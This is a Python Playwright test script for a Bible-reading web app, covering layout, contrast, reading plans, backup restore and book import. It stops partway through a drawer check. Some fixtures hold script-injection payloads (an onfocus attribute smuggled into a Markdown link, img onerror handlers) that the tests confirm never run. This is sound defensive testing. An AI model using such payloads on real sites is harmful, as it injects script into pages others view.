from playwright.sync_api import sync_playwright
from pathlib import Path
from datetime import datetime, timezone
from functools import partial
from http.server import SimpleHTTPRequestHandler, ThreadingHTTPServer
from tempfile import TemporaryDirectory
from threading import Thread
import io, zipfile, zlib
import json
import os
import re

# Serve the real application at its production subpath, with an ephemeral
# loopback-only port; no external services or test user accounts.
ROOT = Path(__file__).resolve().parents[2]
class QuietHandler(SimpleHTTPRequestHandler):
    def log_message(self, *_args):
        pass

site = TemporaryDirectory()
(Path(site.name) / 'v3').symlink_to(ROOT, target_is_directory=True)
server = ThreadingHTTPServer(('127.0.0.1', 0), partial(QuietHandler, directory=site.name))
Thread(target=server.serve_forever, daemon=True).start()
URL = f'http://127.0.0.1:{server.server_port}/v3/'
FIXED_DATE = datetime(2026, 12, 21, 8, tzinfo=timezone.utc)
page_errors=[]
def rgb(v):
 nums=re.findall(r'[\d.]+',v)
 if v.startswith('#'):return tuple(int(v[i:i+2],16) for i in (1,3,5))
 return tuple(map(float,nums[:3]))
def lum(color):
 vs=[x/255 for x in rgb(color)];return sum(w*(x/12.92 if x<=.04045 else ((x+.055)/1.055)**2.4) for x,w in zip(vs,(.2126,.7152,.0722)))
def ratio(a,b):
 x,y=sorted((lum(a),lum(b)));return (y+.05)/(x+.05)
# fresh=True is a new person's first open; otherwise someone at John 3, on day 3 of a plan they started
def init(b,theme='dark',width=390,fresh=False):
 c=b.new_context(viewport={'width':width,'height':844},timezone_id='Asia/Manila',reduced_motion='reduce',service_workers='block')
 p=c.new_page();p.set_default_timeout(12000)
 p.on('pageerror',lambda e:page_errors.append(str(e)))
 p.clock.set_fixed_time(FIXED_DATE)
 p.add_init_script(f"localStorage.setItem('verbo-theme','{theme}');localStorage.setItem('verbo-welcomed','1');"+('' if fresh else "if(!localStorage.getItem('verbo-read'))localStorage.setItem('verbo-read',JSON.stringify({book:'John',ch:3,v:1}));if(!localStorage.getItem('verbo-reading-plans'))localStorage.setItem('verbo-reading-plans',JSON.stringify([{id:'john21',start:'2026-12-19',read:{'John.1':'2026-12-19','John.2':'2026-12-20'},remind:{on:true,time:'07:00'}}]));"))
 p.goto(URL,wait_until='domcontentloaded');p.locator('.hqx .hqc').wait_for();p.locator('.hqtab').first.wait_for();p.evaluate('document.fonts.ready')
 return c,p
def reloadhome(p):
 p.reload(wait_until='domcontentloaded')
 # the app reopens on the page that was being read; go to Home from there
 p.locator('.hqx .hqc, .rinf, .page').first.wait_for()
 if not p.locator('.hqx .hqc').count(): p.wait_for_timeout(700); p.get_by_role('button',name='Home',exact=True).last.click()
 p.locator('.hqx .hqc').wait_for();p.locator('.hqtab').first.wait_for()
def dimensions(p,sel):
 return p.locator(sel).evaluate_all("es=>es.map(e=>({label:e.getAttribute('aria-label')||e.innerText||e.className,w:e.getBoundingClientRect().width,h:e.getBoundingClientRect().height})).filter(e=>e.w<43.9||e.h<43.9)")
def dialog(p):
 p.locator('[role=dialog]:visible').first.wait_for()
 return p.locator('[role=dialog]:visible').evaluate_all("es=>es.map(e=>[e.getAttribute('aria-label'),e.innerText.slice(0,120)])")
with sync_playwright() as pw:
 b=pw.chromium.launch(executable_path=os.environ.get('VERBO_TEST_CHROMIUM') or None)
 # Every page in this run reports anything the content security policy stops: the app's own work must never be stopped.
 csp_hits=[];_ctx=b.new_context
 def _new_context(*a,**k):
   c=_ctx(*a,**k);c.on('console',lambda m:csp_hits.append(m.text[:300]) if 'Content Security Policy' in m.text else None);return c
 b.new_context=_new_context
 for theme,width in [('paper',390),('white',320),('dark',390),('dark',1024)]:
  c,p=init(b,theme,width)
  tok=p.locator('.vb').evaluate("e=>Object.fromEntries(['bg','surface','chip','ink','ink2','muted','primary','on-primary','control','tint','ok','ok-tint','ref','ent','word'].map(k=>[k,getComputedStyle(e).getPropertyValue('--'+k).trim()]))")
  pairs=[('ink','bg',4.5),('ink','surface',4.5),('ink2','surface',4.5),('muted','surface',4.5),('muted','chip',4.5),('primary','surface',4.5),('primary','tint',4.5),('on-primary','primary',4.5),('control','surface',3),('control','chip',3),('ok','ok-tint',4.5),('ent','ok-tint',4.5),('ref','surface',4.5),('word','surface',4.5)]
  vals=[(a+'/'+z,round(ratio(tok[a],tok[z]),2),minimum) for a,z,minimum in pairs]
  assert all(v>=m for _,v,m in vals),vals
  assert not dimensions(p,'.hqx button:visible'),dimensions(p,'.hqx button:visible')
  assert not p.locator('.hqx').evaluate("e=>e.scrollWidth>e.clientWidth")
  assert p.locator('.hqvq').evaluate("e=>e.scrollHeight<=e.clientHeight+1"),'verse truncated'
  assert p.locator('.hqmap').count()==0
  p.get_by_role('button',name='Edit Home',exact=True).click()
  e=p.get_by_role('dialog',name='Edit Home');e.wait_for()
  assert not dimensions(p,'.hqedsh button:visible'),dimensions(p,'.hqedsh button:visible')
  print('LAYOUT/CONTRAST',theme,width,vals,'all touched button targets >=44px',flush=True)
  c.close()
 # Home navigation and interactions on the final candidate.
 c,p=init(b)
 p.locator('.hqc').get_by_role('button',name='Continue',exact=True).click()
 p.locator('.rtop').wait_for();print('Continue opens reader',flush=True)
 reloadhome(p)
 p.locator('.hqc').get_by_role('button',name='Mark read',exact=True).click()
 p.locator('.hqdone').wait_for();print('Mark read updates status',flush=True)
 reloadhome(p);p.locator('.hqdone').wait_for();print('Plan read persists',flush=True)
 p.locator('.hqvq').click();print('Daily verse drawer',dialog(p),flush=True)
 reloadhome(p)
 p.get_by_role('button',name='More for the verse of the day').click()
 e=p.get_by_role('dialog',name='Verse of the day');e.wait_for();print('Daily verse More sheet',e.inner_text(),flush=True)
 e.get_by_role('button',name=re.compile('Background')).click();print('Background chooser',dialog(p),flush=True)
 reloadhome(p)
 p.locator('.hqchip').filter(has_text='Nicodemus').click();print('Person drawer',dialog(p),flush=True)
 reloadhome(p)
 p.get_by_role('tab',name=re.compile('Places?$')).click();p.locator('.hqchip').filter(has_text='Aenon').click();print('Place drawer',dialog(p),flush=True)
 reloadhome(p)
 p.get_by_role('tab',name=re.compile('Topics?$')).click();p.locator('.hqall').click();p.locator('.sheet .hqchip').first.wait_for();p.get_by_role('button',name='Close').last.click();p.locator('.hqtab').first.wait_for();print('More list opens and closes on Home',flush=True)
 reloadhome(p)
 p.get_by_role('tab',name=re.compile('Topics?$')).click();p.locator('.hqchip').filter(has_text='Salvation').click();print('Topic drawer',dialog(p),flush=True)
 reloadhome(p)
 p.get_by_role('button',name='Edit Home',exact=True).click();e=p.get_by_role('dialog',name='Edit Home')
 e.get_by_role('switch',name='Show Recent').click()
 assert e.get_by_role('switch',name='Show Recent').get_attribute('aria-checked')=='false'
 e.get_by_role('button',name='Memorize',exact=True).click()
 assert e.get_by_role('button',name='Memorize',exact=True).get_attribute('aria-pressed')=='false'
 grip=e.get_by_role('button',name=re.compile('Move Today'))
 grip.focus();grip.press('ArrowUp')
 assert e.locator('.hqedr').first.locator('.t').inner_text()=='Today'
 e.get_by_role('button',name='Done',exact=True).click()
 assert p.locator('.hqsec').filter(has=p.get_by_role('heading',name='Recent',exact=True)).count()==0
 assert p.locator('.hqs').filter(has_text='Memorize').count()==0
 reloadhome(p)
 assert p.locator('.hqsec').filter(has=p.get_by_role('heading',name='Recent',exact=True)).count()==0
 assert p.locator('.hqs').filter(has_text='Memorize').count()==0
 conf=p.evaluate("JSON.parse(localStorage.getItem('verbo-home'))")
 assert conf['order'][0]=='today' and conf['off']['recent']==1 and 'mem' not in conf['today']
 print('Home settings hide, reorder, picks persist after reload',conf,flush=True)
 p.get_by_role('button',name='Edit Home',exact=True).click()
 p.get_by_role('button',name='Reset Home to the usual layout').click()
 p.get_by_role('dialog',name='Edit Home').get_by_role('button',name='Done',exact=True).click()
 assert p.locator('.hqs').filter(has_text='Memorize').count()==1
 assert p.locator('.hqsec').filter(has=p.get_by_role('heading',name='Recent',exact=True)).count()==1
 print('Reset restored order and items',flush=True)
 p.locator('.hqs').filter(has_text='Devotion').click()
 # The template is applied just after the page opens; typing before that can be lost.
 p.locator('.ned section.ntpl').first.wait_for()
 # On a slow machine the template can still land after the first typing, so type again until it stays.
 for _ in range(10):
  p.locator('.ned-title').fill('QA Home devotion');p.wait_for_timeout(300)
  if p.locator('.ned-title').input_value()=='QA Home devotion': break
 assert p.locator('.ned-title').input_value()=='QA Home devotion'
 p.locator('.ned[contenteditable=true]').evaluate("e=>{const q=document.createElement('p');q.textContent='QA reflection only';e.append(q);e.dispatchEvent(new InputEvent('input',{bubbles:true}));}")
 p.wait_for_timeout(1700)
 p.get_by_role('button',name='Finish',exact=True).click();p.wait_for_timeout(500)
 reloadhome(p)
 # Home draws before saved notes are read, so wait for the card instead of counting at once.
 p.locator('.hqs').filter(has_text='QA Home devotion').wait_for()
 assert p.locator('.hqs').filter(has_text='QA Home devotion').count()==1
 assert p.locator('.hqs').filter(has_text='Done for today').count()==1
 print('Home Devotion launch -> template -> complete -> reload -> completed card PASS',flush=True)
 c.close()
 # Quota failure must not silently claim a save. Repeat after restoring storage.
 c,p=init(b)
 p.evaluate("""() => { window.__qaQuota=true; const originalSet=Storage.prototype.setItem;
 Storage.prototype.setItem=function(k,v){if(window.__qaQuota && ['verbo-reading-plans','verbo-home'].includes(k))throw new DOMException('QA quota','QuotaExceededError');return originalSet.call(this,k,v)}; }""")
 p.locator('.hqc').get_by_role('button',name='Mark read',exact=True).click()
 assert p.get_by_text('Could not save the reading plan. Try again.',exact=True).count()==1
 assert p.locator('.hqc').get_by_role('button',name='Mark read',exact=True).count()==1
 p.evaluate('window.__qaQuota=false')
 p.locator('.hqc').get_by_role('button',name='Mark read',exact=True).click()
 p.locator('.hqdone').wait_for()
 p.get_by_role('button',name='Edit Home',exact=True).click()
 e=p.get_by_role('dialog',name='Edit Home')
 p.evaluate('window.__qaQuota=true')
 e.get_by_role('switch',name='Show Recent').click()
 assert e.get_by_role('switch',name='Show Recent').get_attribute('aria-checked')=='true'
 assert p.get_by_text('Could not save Home settings. Try again.',exact=True).count()==1
 p.evaluate('window.__qaQuota=false')
 e.get_by_role('switch',name='Show Recent').click()
 assert e.get_by_role('switch',name='Show Recent').get_attribute('aria-checked')=='false'
 print('Storage failures do not claim success; retries work',flush=True)
 c.close()
 # The family tree draws, also while Getting started is still on Home.
 c,p=init(b)
 p.get_by_role('button',name='Library',exact=True).last.click()
 p.get_by_role('button',name=re.compile('^Genealogy')).first.click()
 p.locator('.gtv .gtc button').first.wait_for(timeout=30000)
 print('Genealogy tree draws',flush=True)
 c.close()
 # Books: code in an added file or in a backup never runs, and the text still shows.
 c,p=init(b)
 body=lambda t:re.compile(re.escape(t))
 def openbook(title,says):
  p.get_by_role('button',name=re.compile('^'+re.escape(title))).last.click()
  p.get_by_role('dialog').get_by_role('button',name='Open',exact=True).click()
  p.locator('#ur-html').get_by_text(body(says)).first.wait_for()
  p.wait_for_timeout(600)
  assert p.evaluate("window.__qaRan===undefined"),'Code in a book ran: '+title
  assert p.locator('#ur-html').evaluate("e=>[...e.querySelectorAll('*')].every(x=>[...x.attributes].every(a=>!/^on/i.test(a.name)))"),title
 p.get_by_role('button',name='Library',exact=True).last.click()
 p.get_by_role('button',name='New',exact=True).last.click()
 p.locator('.vri').filter(has_text='Add a file').click()
 p.locator('#vb-in-doc').set_input_files({'name':'qa-book.md','mimeType':'text/markdown','buffer':b'# QA book\n\nGrace and *peace*.\n\n[Link](https://example.com/"onfocus="window.__qaRan=1"autofocus="1"tabindex="0) end'})
 p.get_by_role('button',name=re.compile('^qa-book')).last.wait_for()
 openbook('qa-book','Grace and')
 work={'eng':4,'clean':2,'title':'QA backup book','author':'','cover':None,'nimg':1,'ntab':0,'nsec':1,'order':[0],'toc':[{'t':'One','sec':0,'id':'','lvl':0}],
  'secs':[{'title':'One','txt':'Kept text','e':False,'refs':[],'ents':[],'parts':['<p>Kept text<sup><a class="ufn" href="#" data-h="Note text&lt;img src=x onerror=&quot;window.__qaRan=1&quot;&gt;">1</a></sup></p><p><img src="x" onerror="window.__qaRan=1"></p>']}]}
 backup={'app':'verbo','kind':'backup','v':1,'meta':{'libUser':[{'id':'uqa1','user':True,'work':True,'title':'QA backup book','type':'Books','tag':'EPUB','sub':'QA','size':'1 KB'}],'notes':[{'id':'nqa1','title':'QA restored note','html':'<p>Hello</p>','body':'Hello','createdAt':1,'updatedAt':1}]},'works':{'uqa1':work},
  'local':{'verbo-read':json.dumps({'hl':{'Psalms 23:1':'y'},'marks':{},'book':'John','ch':3,'v':1})}}
 c.close();c,p=init(b);p.on('dialog',lambda d:d.accept())
 p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click()
 with p.expect_navigation(timeout=30000):
  p.locator('#vb-in-restore').set_input_files({'name':'qa.json','mimeType':'application/json','buffer':json.dumps(backup).encode()})
 p.locator('.hqx .hqc, .page, .rinf').first.wait_for();p.wait_for_timeout(1500)
 assert p.evaluate("JSON.parse(localStorage.getItem('verbo-read')).hl['Psalms 23:1']")=='y'
 for _ in range(5):
  if p.locator('.hqx .hqc').count() and not p.locator('[role=dialog]:visible').count(): break
  out=p.get_by_role('button',name=re.compile('^(Done|Close|Back)$'))
  if out.count(): out.last.click()
  p.wait_for_timeout(600)
 p.get_by_role('button',name='Library',exact=True).last.click()
 openbook('QA backup book','Kept text')
 p.locator('#ur-html a.ufn').click()
 p.get_by_role('dialog').get_by_text('Note text').first.wait_for();p.wait_for_timeout(400)
 assert p.evaluate("window.__qaRan===undefined"),'Code in a footnote ran'
 print('Added book and restored backup: no code runs, text, note and highlights are there',flush=True)
 c.close()
 # A new person starts with nothing of their own, and what someone already has stays.
 c,p=init(b,fresh=True);H=p.locator('.hqx');H.get_by_text('Start reading',exact=True).wait_for();p.wait_for_timeout(1500);t=H.inner_text()
 assert 'John 1' in t and 'day 3' not in t and 'Highlight' not in t and 'Search again' not in t and 'Continue reading' not in t,t
 assert not H.get_by_role('heading',name='Recent',exact=True).count(),'Recent shows with nothing in it'
 st=p.evaluate("[JSON.parse(localStorage.getItem('verbo-read')||'{}').hl||{},localStorage.getItem('verbo-reading-plans'),localStorage.getItem('verbo-search')]");assert st[0]=={} and st[1] is None and 'jn 3:16' not in (st[2] or ''),st
 H.get_by_role('button',name='Choose a plan').click();p.get_by_text('John in 21 days').first.wait_for();c.close()
 c,p=init(b)
 p.evaluate("""()=>{localStorage.setItem('verbo-read',JSON.stringify({hl:{'John 3:16':'gold'},marks:{},book:'John',ch:3,v:5}));localStorage.setItem('verbo-search',JSON.stringify({recent:['jn 3:16'],pins:[]}));const d=new Date();localStorage.setItem('verbo-reading-plans',JSON.stringify([{id:'john21',start:d.getFullYear()+'-'+('0'+(d.getMonth()+1)).slice(-2)+'-'+('0'+d.getDate()).slice(-2),read:{},remind:{on:true,time:'07:00'}}]));window.onpagehide=null}""")
 c2=b.new_context(viewport={'width':390,'height':844},timezone_id='Asia/Manila',service_workers='block',storage_state=c.storage_state());c.close();p=c2.new_page();p.set_default_timeout(12000);p.clock.set_fixed_time(FIXED_DATE);p.goto(URL);H=p.locator('.hqx');H.get_by_text('Continue reading',exact=True).wait_for();H.get_by_text('John 3:16 \u00b7 Highlight').wait_for();H.get_by_text('jn 3:16',exact=True).wait_for();H.get_by_text('John in 21 days \u00b7 day 1').wait_for()
 c2.close();print('First open has no sample data; saved highlights, searches and plans stay',flush=True)
 # A slip in the first letter still finds the word, and the backup card says the day and the time.
 c,p=init(b);p.get_by_role('button',name='Search',exact=True).last.click();q=p.locator('input[aria-label="Search"]:visible').first;q.fill('Cukkah');q.press('Enter')
 p.get_by_text('Showing results for Sukkah.').wait_for();p.get_by_text('H5521').first.wait_for()
 q.fill('Sukkah');q.press('Enter');p.get_by_text('Nothing matched').wait_for(state='hidden');p.locator('.gsbest').get_by_text('H5521').wait_for()
 p.evaluate("localStorage.setItem('verbo-lastbackup','2026-12-21T04:46:10.000Z')");p.get_by_role('button',name='Home',exact=True).last.click()
 p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click();p.get_by_text(re.compile('Last full backup: December 21, 2026 at 12:46.PM')).wait_for()
 c.close();print('First-letter slips are corrected; the last backup shows its time',flush=True)
 # A damaged book is not added, and Verbo says why. One wrong letter is enough. A good copy opens.
 def epub(word=b'Word',cut=False):
  o=io.BytesIO();z=zipfile.ZipFile(o,'w');X='<html xmlns="http://www.w3.org/1999/xhtml"><body><h1>One</h1><p>In the beginning was the Word.</p></body></html>'
  z.writestr('META-INF/container.xml','<container><rootfiles><rootfile full-path="c.opf"/></rootfiles></container>')
  z.writestr('c.opf','<package xmlns="http://www.idpf.org/2007/opf" xmlns:dc="http://purl.org/dc/elements/1.1/"><metadata><dc:title>QA Small Book</dc:title></metadata><manifest><item id="a" href="a.xhtml" media-type="application/xhtml+xml"/></manifest><spine><itemref idref="a"/></spine></package>')
  z.writestr('a.xhtml',X);z.close();r=o.getvalue().replace(b'was the Word',b'was the '+word);return r[:len(r)//2] if cut else r
 c,p=init(b);p.get_by_role('button',name='Library',exact=True).last.click()
 def addbook(name,data):
  p.get_by_role('button',name='New',exact=True).last.click();p.locator('.vri').filter(has_text='Add a file').click();p.locator('#vb-in-book').set_input_files({'name':name,'mimeType':'application/epub+zip','buffer':data})
 note=p.locator('section[role=alert]')
 addbook('qa.epub',epub(b'Lord'));note.get_by_text("1 of its 1 parts").or_(note.get_by_text('None of its text can be read')).wait_for()
 addbook('qa.epub',epub(cut=True));note.get_by_text('didn\u2019t finish downloading').wait_for()
 addbook('qa.epub',b'<!doctype html><p>Sign in</p>'*9);note.get_by_text('isn\u2019t an EPUB file').wait_for()
 addbook('qa.epub',epub());p.get_by_text('QA Small Book was added').wait_for();note.wait_for(state='hidden')
 c.close();print('Damaged books are refused with a reason; a good copy opens',flush=True)
 # The same for a PDF: one that can't open is refused, one with damage inside is added with a line that says so, an odd but whole one is added with no line.
 def pdf(n=3):
  z=lambda k:zlib.compress(('BT /F1 14 Tf 40 300 Td (Page %d says grace and peace to you all.) Tj ET'%k).encode())
  o=[b'<</Type/Catalog/Pages 2 0 R>>',b'<</Type/Pages/Count %d/Kids[%s]>>'%(n,b' '.join(b'%d 0 R'%(4+2*k) for k in range(n))),b'<</Type/Font/Subtype/Type1/BaseFont/Helvetica>>']
  for k in range(n):o+=[b'<</Type/Page/Parent 2 0 R/MediaBox[0 0 300 400]/Resources<</Font<</F1 3 0 R>>>>/Contents %d 0 R>>'%(5+2*k),b'<</Filter/FlateDecode/Length %d>>\nstream\n%s\nendstream'%(len(z(k+1)),z(k+1))]
  r=b'%PDF-1.4\n';at=[]
  for i,x in enumerate(o):at.append(len(r));r+=b'%d 0 obj\n%s\nendobj\n'%(i+1,x)
  return r+b'xref\n0 %d\n0000000000 65535 f \n%s'%(len(o)+1,b''.join(b'%010d 00000 n \n'%x for x in at))+b'trailer\n<</Size %d/Root 1 0 R>>\nstartxref\n%d\n%%%%EOF\n'%(len(o)+1,len(r))
 c,p=init(b);p.get_by_role('button',name='Library',exact=True).last.click();note=p.locator('section[role=alert]')
 g=pdf();q=g.rindex(b'endstream')-20;w=g.index(b'8 0 obj');e=g.index(b'endobj',w)+6
 addbook('cut.pdf',g[:len(g)//2]);note.get_by_text('didn\u2019t finish downloading').wait_for()
 addbook('page.pdf',b'<!doctype html><p>Sign in</p>'*9);note.get_by_text('isn\u2019t a PDF file').wait_for()
 addbook('empty.pdf',b'');note.get_by_text('empty.pdf: there is nothing to read in it').wait_for()
 addbook('letter.pdf',g[:q]+bytes([g[q]^4])+g[q+1:]);p.get_by_text('letter was added. Part of this file is damaged').wait_for()
 addbook('gone.pdf',g[:w]+b' '*(e-w)+g[e:]);p.get_by_text('gone was added. One page in this file can\u2019t be read').or_(p.get_by_text('gone was added. Some pages')).wait_for()
 addbook('odd.pdf',b'junk\n'+g.replace(b'startxref\n',b'startxref\n7')+b'\0'*50);p.get_by_text(re.compile(r'^odd was added\.$')).wait_for()
 c.close();print('Damaged PDFs are refused or marked; an odd but whole one is added as it is',flush=True)
 # A book whose saved text is gone can be added again, into its own place; one that is still there is not added twice.
 c,p=init(b);qa=epub();DB="""(f)=>new Promise((ok,no)=>{const q=indexedDB.open('verbo-lib',2);q.onerror=no;q.onsuccess=()=>{const d=q.result,t=d.transaction(['meta','works','files'],'readwrite'),m=t.objectStore('meta').get('libUser');let r;m.onsuccess=()=>{r=(m.result||[]).filter(x=>x.user&&x.id[0]==='u');
  if(f==='lose')r.forEach(x=>{t.objectStore('works').delete(x.id);t.objectStore('files').delete(x.id)});if(f==='old')t.objectStore('meta').put(m.result.map(x=>{const y={...x};delete y.fsha;return y}),'libUser')};t.oncomplete=()=>{d.close();ok(r.map(x=>[x.id,x.title]))}}})"""
 def reopen(how):
  p.wait_for_timeout(700);r=p.evaluate(DB,how);p.reload(wait_until='domcontentloaded');p.locator('.hqc').wait_for();p.get_by_role('button',name='Library',exact=True).last.click();return r
 p.get_by_role('button',name='Library',exact=True).last.click();addbook('qa.epub',qa);p.get_by_text('QA Small Book was added').wait_for();p.clock.set_fixed_time(datetime(2026,12,21,9,tzinfo=timezone.utc));addbook('note.txt',b'Alpha and Omega');p.get_by_text('note was added').wait_for()
 first=reopen('look');assert len(first)==2,first
 addbook('qa.epub',qa);p.get_by_text('QA Small Book is already in your library').wait_for()
 for how in ('lose','old'):
  if how=='old': reopen('old')
  reopen('lose');addbook('qa.epub',qa);p.get_by_text('QA Small Book is back in your library').wait_for();addbook('note.txt',b'Alpha and Omega');p.get_by_text('note is back in your library').wait_for()
  assert sorted(reopen('look'))==sorted(first),(how,first)
 p.clock.set_fixed_time(datetime(2026,12,21,10,tzinfo=timezone.utc));reopen('old');addbook('note.txt',b'Alpha and Order');p.get_by_text('note was added').wait_for();assert len(reopen('look'))==3 # same name and size, other words
 p.clock.set_fixed_time(datetime(2026,12,21,11,tzinfo=timezone.utc));addbook('good.pdf',pdf());p.get_by_text('good was added').wait_for();reopen('lose');addbook('good.pdf',pdf());p.get_by_text('good is back in your library').wait_for();assert len(reopen('look'))==4
 c.close();print('A lost book can be added again',flush=True)
 # A restore is one step: when a write is refused, everything stays as it was and Verbo says so.
 c,p=init(b);p.on('dialog',lambda d:d.accept())
 saved="""async()=>{const d=await new Promise(r=>{const q=indexedDB.open('verbo-lib',2);q.onsuccess=()=>r(q.result)});const o=[localStorage.getItem('verbo-read'),localStorage.getItem('verbo-folders')];
 for(const s of ['works','files','meta']){const S=()=>d.transaction(s).objectStore(s),get=q=>new Promise(r=>{q.onsuccess=()=>r(q.result)});const k=await get(S().getAllKeys());o.push(k.filter(x=>!String(x).startsWith('pre')));if(s==='meta')o.push(await get(S().get('notes')))}d.close();return JSON.stringify(o)}"""
 p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click();p.wait_for_timeout(1500)
 full=dict(backup,files={'fqa1':{'type':'text/plain','name':'a.txt','data':'data:text/plain;base64,aGk='}},local=dict(backup['local'],**{'verbo-folders':'[{"id":"fq","n":"QA"}]'}))
 give=lambda:p.locator('#vb-in-restore').set_input_files({'name':'qa.json','mimeType':'application/json','buffer':json.dumps(full).encode()})
 before=p.evaluate(saved)
 p.evaluate("""()=>{const put=IDBObjectStore.prototype.put,set=Storage.prototype.setItem;window.__qaStop='put';IDBObjectStore.prototype.put=function(v,k){if(window.__qaStop==='put'&&k==='uqa1')throw new DOMException('QA quota','QuotaExceededError');return put.call(this,v,k)};
 Storage.prototype.setItem=function(k,v){if(window.__qaStop==='set'&&k==='verbo-folders')throw new DOMException('QA quota','QuotaExceededError');return set.call(this,k,v)}}""")
 for stop in ['put','set']:
  p.evaluate('s=>{window.__qaStop=s}',stop);give()
  d=p.get_by_role('dialog').filter(has_text='Backup not restored');d.get_by_text('Nothing was changed').wait_for()
  assert p.evaluate(saved)==before,'A stopped restore changed something: '+stop
  d.get_by_role('button',name='Done').last.click();p.wait_for_timeout(500)
 # With no room for the files, the rest can come back now and the files later.
 p.evaluate("window.__qaStop='put'");give()
 with p.expect_navigation(timeout=30000): p.get_by_role('button',name='Restore without them').click()
 p.get_by_role('dialog').get_by_text('Left out: 1 book and 1 file').wait_for();part=p.evaluate(saved)
 assert 'nqa1' in part and 'Psalms 23:1' in part and 'uqa1' not in part and 'fqa1' not in part,part
 p.get_by_role('dialog').get_by_role('button',name='Done').last.click();p.wait_for_timeout(500)
 p.get_by_role('button',name='Open menu').last.click();p.get_by_role('button',name=re.compile('^Offline and backup')).last.click();p.wait_for_timeout(500)
 with p.expect_navigation(timeout=30000): give()
 p.wait_for_timeout(1500);after=p.evaluate(saved);assert all(x in after for x in ['uqa1','fqa1','nqa1','Psalms 23:1','QA']),after
 print('A stopped restore changes nothing; trying again brings everything',flush=True)
 c.close()
 # Two windows of one person: neither undoes the other's highlights. A full phone says so and saves later.
 c,p=init(b);p2=c.new_page();p2.set_default_timeout(12000);p2.on('pageerror',lambda e:page_errors.append(str(e)))
 def reader(q):
  q.get_by_role('button',name='Read',exact=True).last.click();q.locator('.rtop').wait_for();q.get_by_role('button',name=re.compile('^16For God so loved')).first.wait_for()
 def mark(q,start):
  q.get_by_role('button',name=re.compile('^'+start)).first.dispatch_event('click');q.locator('.vbdot').first.click();q.wait_for_timeout(500);q.keyboard.press('Escape');q.wait_for_timeout(300)
 hl="Object.keys(JSON.parse(localStorage.getItem('verbo-read')).hl)"
 p2.add_init_script("localStorage.setItem('verbo-welcomed','1');");p2.goto(URL,wait_until='domcontentloaded');p2.locator('.hqx .hqc').wait_for();p2.locator('.hqtab').first.wait_for()
 reader(p);reader(p2)
 mark(p2,'17For God did not');assert 'John 3:17' in p2.evaluate(hl),p2.evaluate(hl)
 p.locator('.rscroll').evaluate("e=>{e.scrollTop+=900}");p.wait_for_timeout(600)
 mark(p,'19And this is')
 both=p.evaluate(hl);assert 'John 3:17' in both and 'John 3:19' in both,both
 p.evaluate("""() => { window.__qaQuota=true; const set=Storage.prototype.setItem;Storage.prototype.setItem=function(k,v){if(window.__qaQuota&&k==='verbo-read')throw new DOMException('QA quota','QuotaExceededError');return set.call(this,k,v)}; }""")
 mark(p,'20Everyone who does');p.get_by_text(re.compile('^Not saved yet')).first.wait_for()
 assert 'John 3:20' not in p.evaluate(hl)
 p.evaluate('window.__qaQuota=false');p.wait_for_function(hl+".includes('John 3:20')",timeout=20000)
 print('Two windows keep both highlights; a full phone says so and saves later',flush=True)
 c.close()
 # Lists open the bottom drawer first: the list stays put behind it, Back closes it, and its button opens the page.
 drawer_errors=[]
 def lists(theme,width,height=844,ts=1,motion='reduce'):
  c=b.new_context(viewport={'width':width,'height':height},timezone_id='Asia/Manila',reduced_motion=motion,service_workers='block')
  p=c.new_page();p.set_default_timeout(8000);p.on('pageerror',lambda e:page_errors.append(str(e)));p.clock.set_fixed_time(FIXED_DATE)
  read=json.dumps({'hl':{'John 3:16':'gold','Psalms 23:1':'gold'},'marks':{},'book':'John','ch':3,'v':1})
  p.add_init_script(f"if(!localStorage.getItem('verbo-read'))localStorage.setItem('verbo-read',{json.dumps(read)});localStorage.setItem('verbo-theme','{theme}');localStorage.setItem('verbo-welcomed','1');"+(f"localStorage.setItem('verbo-disp',JSON.stringify({{ts:{ts}}}));" if ts!=1 else ''))
  p.goto(URL,wait_until='domcontentloaded');p.locator('.hqx .hqc').wait_for();p.locator('.hqtab').first.wait_for();p.evaluate('document.fonts.ready')
  if ts!=1: assert p.evaluate("getComputedStyle(document.documentElement).getPropertyValue('--ts0').trim()")==str(ts),'large text is not on'
  dlg=p.locator('.sheet[role=dialog]:visible')
  top="e=>{let x=e;while(x&&!(x.scrollHeight>x.clientHeight+4&&/auto|scroll/.test(getComputedStyle(x).overflowY)))x=x.parentElement;return x?Math.round(x.scrollTop):0}"
  def tap(name,*a):
   # Run every list and report all that fail together.
   try: tap1(name,*a)
   except Exception as e:
    shown=[x[:400].replace('\n',' | ') for x in dlg.all_inner_texts()]
    drawer_errors.append((theme,width,ts,name));print('DRAWER FAILED',theme,width,ts,name,str(e)[:500].replace('\n',' '),'SHOWN',shown,flush=True)
    for _ in range(3):
     if not dlg.count(): break
     p.keyboard.press('Escape');p.wait_for_timeout(300)
  def tap1(name,row,title,button,says=()):
   row=row.first;row.wait_for();row.scroll_into_view_if_needed();p.wait_for_timeout(350)
   t0=row.evaluate(top);y0=round(row.bounding_box()['y']);h=p.evaluate('location.href');row.click()
   d=dlg.filter(has_text=title).first;d.wait_for()
   if motion!='reduce': # in Search the tapped row itself grows into the drawer
    an=d.evaluate("e=>[getComputedStyle(e).animationName,getComputedStyle(e).animationDuration]");assert an==['vbrise','0.32s'] or name[:6]=='search' and an[0]=='none',(name,an);p.wait_for_timeout(500)
   for t in says: d.get_by_text(re.compile(t)).first.wait_for()
   p.wait_for_timeout(250)
   if name=='concordance': assert d.locator('.pvhit').first.evaluate("e=>[e,...e.parentElement.querySelectorAll('.sc-interp')].every(x=>getComputedStyle(x).display==='inline')")
   assert dlg.count()==1,(name,'more than one drawer')
   box=d.bounding_box();vw=p.viewport_size['width'];vh=p.viewport_size['height']
   assert abs(box['y']+box['height']-vh)<3,(name,box);assert box['y']>vh*.08,(name,'fills the screen',box);assert box['width']<=min(vw,641),(name,box)
   assert not d.evaluate("e=>[...e.querySelectorAll('.sbody')].some(x=>x.scrollWidth>x.clientWidth+1)"),(name,'too wide')
   go=d.get_by_role('button',name=re.compile(button)).last;go.scroll_into_view_if_needed();g=go.bounding_box();assert g['height']>=43.9 and g['y']+g['height']<=vh+1,(name,g)
   assert row.is_visible(),(name,'the list went away');assert row.evaluate(top)==t0 and abs(round(row.bounding_box()['y'])-y0)<2,(name,'the list moved')
